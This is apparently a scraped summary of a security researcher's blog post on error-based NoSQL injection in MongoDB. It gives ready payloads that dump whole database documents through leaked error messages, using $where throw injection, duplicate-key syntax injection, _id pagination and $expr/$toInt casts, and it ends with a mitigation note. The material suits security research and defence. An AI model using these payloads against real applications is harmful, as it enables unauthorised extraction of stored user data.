---
title: "NoSQL error-based injection"
author: Reino Mostert (SensePost)
url: https://sensepost.com/blog/2025/nosql-error-based-injection/
date_published: 2025-03-15
date_scraped: 2026-11-28
platform: personal-blog
disclosed_report: none
bounty: not stated
vuln_class: nosqli
---

<!-- Raw scraped text below. Candidate #16. Novel error-based NoSQLi: fast full-document exfil via throw/Error, plus $expr/$function variants. -->

# SensePost: NoSQL error-based injection (novel, fast full-document exfil)

Normal NoSQLi extraction is slow (boolean `$where`/`$regex` char-by-char, or time-based). NoSQLi has no UNION/stacked-query equivalent (unless injecting an aggregate pipeline). BUT NoSQL produces error messages, so error-based injection (fast) is possible IF the app leaks the NoSQL server's error messages to the user.

## $where error-based (dump the full current document)
Use `throw` with the `this` object (current document) as the error-message argument -> the error shows the FIRST full document (processing stops at the error):
```
throw new Error(JSON.stringify(this))
```
Into an existing `$where`: escape existing strings, start a new command with `;`, add the throw, end with `;` and fix the trailing quote. For `{"$where":"this.username='bob' && this.password=='...'"}` inject into username:
```
'; throw new Error(JSON.stringify(this));'
```
-> `{"$where":"this.username=''; throw new Error(JSON.stringify(this)); '' && this.password=='...'"}`. (A null byte after `throw` also kills trailing text.)

## Add your own $where (syntax injection, not already $where)
Into `{"username":"bob"}` inject:
```
","username":{"$ne":""},"$where":"throw new Error(JSON.stringify(this))
```
-> `{"username":"","username":{"$ne":""},"$where":"throw new Error(JSON.stringify(this))"}` (redefine username so it matches all users; duplicate-key).

## Paginate to later documents
Skip already-dumped docs. By username list:
```
if (!['bob','sue'].includes(this.username)) {throw new Error(JSON.stringify(this))}
```
Better - by the disclosed `_id` (just bump the `_id` each round):
```
if (this._id>'66d5ef7d01c52a87f75e739c') {throw new Error(JSON.stringify(this))}
```

## $expr / $function error-based (no $where needed)
Less useful (you must know field names; no access to the whole `this` document, only the fields you name). Exfil the username field:
```
$expr:{$function:{body:function(username){throw new Error(username);},args:["$username"],lang:"js"}}
```
Shorter equivalent via a cast error (string->int shows the value in the error):
```
"$expr": {"$toInt": ["$username"]}
```

## Lesson
When the app leaks DB error messages, error-based NoSQLi dumps whole documents (incl. UNKNOWN field names) far faster than boolean/time blind. Prerequisite: error-message leakage (which is also why "generalize DB errors" is a real mitigation - see Rocket.Chat #14). `$expr`+`$toInt` works even where `$where` JS is disabled.
